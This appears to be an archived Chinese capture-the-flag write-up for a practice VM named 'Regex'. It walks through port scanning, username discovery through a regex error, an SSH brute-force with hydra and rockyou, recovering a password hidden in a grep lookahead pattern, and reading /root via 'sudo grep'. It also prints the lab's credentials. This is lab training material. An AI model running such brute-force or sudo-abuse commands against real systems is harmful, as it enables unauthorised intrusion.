---
title: 群友靶机之Regex
author: cyl-love
blog_name: cyl 的知识库
blog_url: https://cyl-love.github.io/
source_url: https://cyl-love.github.io/posts/32329.html
published_at: '2025-12-24'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags: []
summary: Web 安全、CTF 与渗透测试学习笔记
license: 版权归原作者所有
content_hash: sha256:632c6f15d5b8a341dedec3082576d7152de40855c04f8f5b605b667f1083a4cd
---

> **原文标题**：群友靶机之Regex
> **作者 / 博客**：cyl-love（[cyl 的知识库](https://cyl-love.github.io/)）
> **原文链接**：<https://cyl-love.github.io/posts/32329.html>
> **发布日期**：2025-12-24 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

获取靶机地址：https://maze-sec.com/

QQ群：`660930334`

# 配置：

```mysql
靶机用VirtualBox制作，VMware导入可能网卡不兼容
用户:todd 密码:qq660930334
1. 启动虚拟机时按`e`键进入GRUB编辑模式
2. 修改启动参数：将`ro`改为`rw single init=/bin/bash`
3. 按Ctrl+X启动进入单用户模式
vim /etc/network/interfaces
allow-hotplug ens33
iface ens33 inet dhcp

ip link set ens33 up
dhclient ens33
reboot -f
```

# 端口扫描

![image-20251221200240753](./images/01.webp)

```
22,80,5000端口，80端口什么都没有，切入点应该在5000端口上了
```

# 服务探测

![image-20251221200452656](./images/02.webp)

```
进来是一个邮箱验证，目录扫描也没有什么tips点上，常规查看源码发现有一个被注释掉了的邮箱地址，看看有什么用先
```

![image-20251221200812511](./images/03.webp)

```
只是单纯的返回了邮箱验证正确，搜regax存在个redos攻击，那么可能验证的邮箱是用的正则匹配，可能存在redos攻击获得报错信息，刚好获得一个用户名信息---cyllove，那么就去ssh爆破
```

![image-20251221201433862](./images/04.webp)

# 爆破ssh

```
hydra -l cyllove -P /usr/share/wordlists/rockyou.txt 192.168.44.147 ssh
cyllove/pandora
```

![image-20251221202757561](./images/05.webp)

# 权限转移

![image-20251221202845317](./images/06.webp)

```
echo "$1"|grep -P '^(?=z)(?=.)(?=zY)(?=.*)(?=zYA)(?=zYAz)(?=.{4}8)(?=.{4}8G)(?=.{4}8GO)(?=.{4}8GOz)(?=.{4}8GOz3)(?=.{4}8GOz3O)(?=.{4}8GOz3OX)(?=.{4}8GOz3OXD)(?=.{12}k)(?=.{12}ki)(?=.{12}kim)(?=.{12}kimb)(?=.{12}kimbh)(?=.{12}kimbhR)(?=.{12}kimbhR2)(?=.{12}kimbhR24)(.){20}$'
[[ $? -eq 0 ]] && echo "Password Correct."
```

```
正则强匹配获得密码zYAz8GOz3OXDkimbhR24，ssh连接上去
```

# 权限提升

![image-20251221203616576](./images/07.webp)

```
给了权限个grep,sudo grep -Pnr . /root
可以直接过滤出root.txt,也可以获得root密码
t17Wej73Ugw39iphHxvK
```

![image-20251221203924867](./images/08.webp)

![image-20251221204010862](./images/09.webp)

![image-20251221204116176](./images/10.webp)
